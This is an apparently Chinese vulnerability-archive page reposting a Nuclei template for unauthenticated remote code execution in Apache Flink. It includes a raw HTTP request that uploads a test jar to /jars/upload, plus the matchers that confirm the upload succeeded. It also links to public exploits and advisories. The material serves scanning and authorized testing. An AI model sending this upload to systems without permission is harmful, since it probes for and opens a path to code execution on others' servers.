---
title: 'apache-flink-unauth-rce: Apache Flink - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Flink
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-flink-unauth-rce.yaml
biupoc_url: https://poc.biu.life/ti/7V71dECFAlZXSsP-ENQ5CCDeg5ccWKDoAMl3Hy2hs1KD1zJUiZ1YtvSukmnln2POQe5Lp58EMzR4W1iV_V2reDod5Pt_W_uU4CaWp9RSNg
references:
- https://github.com/LandGrey/flink-unauth-rce
- https://beaglesecurity.com/blog/vulnerability/apache-flink-unauth-rce.html
- https://www.exploit-db.com/exploits/48978
- https://nsfocusglobal.com/advisory-apache-flink-remote-code-execution-vulnerability/
- https://s4e.io/tools/apache-flink-unauth-rce-vulnerability-scanner
- https://www.rapid7.com/db/modules/exploit/multi/http/apache_flink_jar_upload_exec/
- https://flink.apache.org/what-is-flink/security/
---

# apache-flink-unauth-rce: Apache Flink - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7V71dECFAlZXSsP-ENQ5CCDeg5ccWKDoAMl3Hy2hs1KD1zJUiZ1YtvSukmnln2POQe5Lp58EMzR4W1iV_V2reDod5Pt_W_uU4CaWp9RSNg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Flink
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Flink contains an unauthenticated remote code execution vulnerability.

## PoC

```yaml
id: apache-flink-unauth-rce

info:
  name: Apache Flink - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: Apache Flink contains an unauthenticated remote code execution vulnerability.
  reference:
    - https://www.exploit-db.com/exploits/48978
    - https://adamc95.medium.com/apache-flink-1-9-x-part-1-set-up-5d85fd2770f3
    - https://github.com/LandGrey/flink-unauth-rce
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-94,CWE-434
  metadata:
    max-request: 1
  tags: apache,flink,rce,intrusive,unauth,vuln

http:
  - raw:
      - |
        POST /jars/upload HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data;boundary=8ce4b16b22b58894aa86c421e8759df3

        --8ce4b16b22b58894aa86c421e8759df3
        Content-Disposition: form-data; name="jarfile";filename="poc.jar"
        Content-Type:application/octet-stream

          {{randstr}}
        --8ce4b16b22b58894aa86c421e8759df3--

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "application/json"
        part: header
        condition: and

      - type: word
        words:
          - "success"
          - "_poc.jar"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022047a9f7680854b830ef29597aa091ea3a23e2c714a9178eabe448a7480aa95be6022100c0a3fbf852a58b2c775101711ce606de5b4e17dfdedc79503d3f372c42dfcee0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apache-flink-unauth-rce-apache-flink-remote-code-execution.yaml`](../../pocs/2025/2025_apache-flink-unauth-rce-apache-flink-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-flink-unauth-rce.yaml
- https://github.com/LandGrey/flink-unauth-rce
- https://beaglesecurity.com/blog/vulnerability/apache-flink-unauth-rce.html
- https://www.exploit-db.com/exploits/48978
- https://nsfocusglobal.com/advisory-apache-flink-remote-code-execution-vulnerability/
- https://s4e.io/tools/apache-flink-unauth-rce-vulnerability-scanner
- https://www.rapid7.com/db/modules/exploit/multi/http/apache_flink_jar_upload_exec/
- https://flink.apache.org/what-is-flink/security/
